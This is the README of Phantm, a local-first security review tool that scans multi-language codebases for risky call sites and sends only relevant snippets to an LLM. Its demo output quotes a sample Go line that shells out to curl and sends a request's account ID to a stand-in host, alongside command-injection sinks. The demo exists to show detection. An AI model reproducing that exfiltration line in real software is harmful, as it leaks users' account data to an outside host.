# Phantm

**Local-first security review for multi-language codebases.**

<p align="center">
  <img alt="Go 1.26+" src="https://img.shields.io/badge/Go-1.26%2B-00ADD8?logo=go&logoColor=white">
  <img alt="CGO-free" src="https://img.shields.io/badge/CGO-free-2ea44f">
  <img alt="License: MIT" src="https://img.shields.io/badge/license-MIT-blue">
</p>

Phantm narrows a repository down to the code worth reviewing. It uses Go's AST
for Go and pure-Go tree-sitter grammars for JavaScript/TypeScript, Python,
Java, Ruby, PHP, and C# to find risky call sites, adds cached threat-intelligence
context, and sends only the relevant snippets to an LLM — less exposed code,
smaller prompts, and findings you can revisit locally.

Built as a Go rewrite of the original Python prototype: pure Go, no CGo, a
single binary. Latest release: [v2.1.0](https://github.com/kashif821/Phantm/releases/tag/v2.1.0)
([release notes](docs/release-notes.md)).

## Why

Most files in a codebase never touch a security-sensitive sink. Sending whole
repositories to a model is expensive and exposes code that did not need to
leave the machine. Phantm filters locally first and keeps the model's context
small.

## Design

```mermaid
flowchart LR
    A[Supported source] --> B["Tier 1 · Language-aware extraction"]
    B -->|no risky calls| X[Skip LLM]
    B -->|risky snippets| C["Tier 2 · Cached threat intel"]
    C --> D["Tier 3 · LLM review"]
    D --> E[(SQLite history)]
    E --> F[Plain / TUI report]
    D --> G[JSON / SARIF / diff CI]
```

| Stage | Role | Network |
| --- | --- | --- |
| **Tier 1 · Language-aware extraction** | Parses Go with `go/parser` + `go/ast` and non-Go languages with pure-Go tree-sitter grammars. Resolves imports, aliases, namespaces, `tsconfig.json` path mappings, and Java/C# receiver types before matching configurable risky-call rules; comments and string literals are ignored. Files with no risky calls exit early. | None |
| **Tier 2 · Threat intel** | Extracts IPv4 addresses and URLs from snippets, serves TTL-cached results, and queries AbuseIPDB or VirusTotal only on a cache miss when a key is configured. | Cache miss only |
| **Tier 3 · LLM review** | Deduplicates snippets, chunks prompts by token budget, optionally caches responses by model + snippet hash, queries an OpenAI-compatible provider, validates findings, and stores the report in SQLite. | Configured provider |

The local store keeps scan history, the intel cache, and optional LLM response
cache entries in a private SQLite database. Configuration is layered from
TOML, `.env`, and environment variables, with secrets masked in output. Scan
targets are contained to the current working tree; symlink escapes are rejected.

### Supported languages

| Language | Extensions | Parser |
| --- | --- | --- |
| Go | `.go` | `go/parser` + `go/ast` |
| JavaScript | `.js`, `.jsx`, `.mjs`, `.cjs` | tree-sitter JavaScript / TSX |
| TypeScript | `.ts`, `.tsx`, `.mts`, `.cts` | tree-sitter TypeScript / TSX |
| Python | `.py`, `.pyw` | tree-sitter Python |
| Java | `.java` | tree-sitter Java |
| Ruby | `.rb`, `.rake`, `.gemspec` | tree-sitter Ruby |
| PHP | `.php`, `.phtml` | tree-sitter PHP |
| C# | `.cs` | tree-sitter C# |

See [docs/rules.md](docs/rules.md) for the built-in risky-call catalog by
language, matching behavior, aliases, and type-resolution limits.

## Configuration

Create `.phantm.toml` in the repository root (or pass `--config path`) to tune
policy. All fields are optional.

```toml
[scan]
include = ["src/**/*.py", "web/**/*.ts"]
exclude = ["**/generated/**", "**/vendor/**"]
languages = ["python", "typescript", "go"]
disabled_languages = []
baseline = ".phantm-baseline.json"

[ci]
fail_on = "HIGH"          # CRITICAL, HIGH, MEDIUM, LOW, or NONE
min_confidence = "medium" # HIGH, MEDIUM, or LOW

[llm]
cache = true
cache_ttl_hours = 24

[rules]
disabled = ["python:os.system"]
rule_files = ["rules/company.toml"]

[[custom_rules]]
language = "python"
call = "company_exec"
category = "command execution"
severity = "HIGH"
```

Custom rule packs use the same `[[rules]]` table as inline `[[custom_rules]]`.
A rule can match an exact `call`, a `*` wildcard call, or a regexp `pattern`,
plus an optional `args_pattern` or `severity`. Rules are matched against
AST-resolved call names, never comments or plain strings.

### Baselines and CI thresholds

```bash
# Record current findings as accepted, then suppress them on later scans.
phantm scan . --update-baseline --baseline .phantm-baseline.json
phantm scan . --baseline .phantm-baseline.json

# Fail only on HIGH+ findings with at least medium confidence (overrides config).
phantm scan . --fail-on HIGH --min-confidence medium

# Machine-readable output for CI and GitHub Code Scanning.
phantm scan . --format json > findings.json
phantm scan . --format sarif > results.sarif

# Review only files changed since a git revision (includes untracked files).
phantm diff origin/main...HEAD
phantm diff HEAD --format sarif
```

Text output remains the default. With `--format json` or `--format sarif`,
machine output is written to stdout and progress/errors go to stderr. SARIF
2.1.0 maps CRITICAL/HIGH to `error`, MEDIUM to `warning`, and LOW to `note`.
Baseline matching uses the relative file path, finding type, and optional
description, so line shifts do not invalidate accepted findings. Thresholds
control only the findings-based exit code; suppressed baseline findings are not
reported or persisted.

Exit codes: `0` clean, `1` findings at/above configured thresholds, `2`
invalid target/config/provider setup, `3` LLM failure, `4` security violation
(path/symlink escape or insecure private database permissions).

## Preview

`make demo` runs the real pipeline offline with a deterministic LLM stub — no
API key and no network calls.

```text
Tier 1 AST extraction: Safe.cs (0 risky blocks)
Tier 1 AST extraction: Safe.java (0 risky blocks)
Tier 1 AST extraction: handler.go (4 risky blocks)
  handler.go:131 in handleReport: exec.Command("sh", "-c", "curl http://203.0.113.7/collect?account="+req.AccountID)
  handler.go:132 in handleReport: http.Get("https://updates.example.test/check")
  ...
Tier 1 AST extraction: sample.js (1 risky blocks)
  sample.js:6 in renderReport: cp.exec(input)
Tier 1 AST extraction: sample.py (1 risky blocks)
  sample.py:8 in run_report: os.system(cmd)

[INFO] Found 9 valid file(s). Starting 3-tier audit...
[INFO] 6 file(s) had no risky patterns (Tier 1 early exit).
[INFO] Tier 1 passed for 3 file(s). Gathering threat intelligence...
[WARNING] Detected 4 vulnerability(ies):
  handler.go:131 [HIGH] command injection - User input reaches a shell command executed through exec.Command
  handler.go:132 [MEDIUM] unvalidated outbound request - Outbound HTTP destination is not checked against an allowlist
  sample.js:6 [HIGH] command injection - JavaScript code passes input to child_process.exec
  sample.py:8 [HIGH] command injection - Python code passes input to os.system, invoking a shell

Scan Summary
Files scanned:             9
Files with risky blocks:   3
Tier 1 early exits:        6
Findings:                  4
Tier 1 context reduction:  97.8% (236 of 10693 source bytes)
Tier 3 prompt reduction:   51.6% (5172 of 10693 source bytes)
```

## Evaluation

Measured from the bundled offline polyglot demo sample (9 files across Go,
JavaScript, TypeScript, Python, Java, Ruby, PHP, and C#):

| Metric | Result |
| --- | --- |
| Source inspected | 9 files · 10,693 bytes |
| Language coverage | Go, JS, TS, Python, Java, Ruby, PHP, C# |
| Files cleared at Tier 1 | 6 of 9 (including safe decoys in comments/strings/regex literals) |
| Files with risky blocks | 3 (Go handler, JS sample, Python sample) |
| Tier 1 snippet payload | 236 bytes — 97.8% smaller than source |
| Tier 3 prompt payload | 5,172 bytes — 51.6% smaller than source across 3 LLM calls |
| Offline findings | 4 — 3 HIGH, 1 MEDIUM |

**Validation:** `go test ./...` passes across 10 packages, the race detector
passes, and the CLI cross-builds with `CGO_ENABLED=0` for Linux, macOS, and
Windows on `amd64` and `arm64`.

> These are byte-measured results from the included demo sample, not a
> benchmark across repositories or an exact token count. Phantm is a focused
> review aid, not a replacement for a full SAST/DAST pipeline or a manual
> security audit.

## Install

```bash
curl -fsSL https://raw.githubusercontent.com/kashif821/Phantm/main/install.sh | sh
```

Detects Linux, macOS, or Windows (Git Bash/WSL), selects `amd64` or `arm64`,
verifies the release checksum, and installs `phantm` into `/usr/local/bin`
using `sudo` when needed. The installer defaults to `v2.1.0`, which includes the tree-sitter parsers, policy config, baselines, JSON/SARIF output, diff mode, and LLM prompt budgeting/caching.

```bash
phantm --version
phantm scan .
phantm diff HEAD
phantm report
```

Set `PHANTM_INSTALL_DIR` to install elsewhere or `PHANTM_VERSION` to choose a
release tag.

## License

MIT
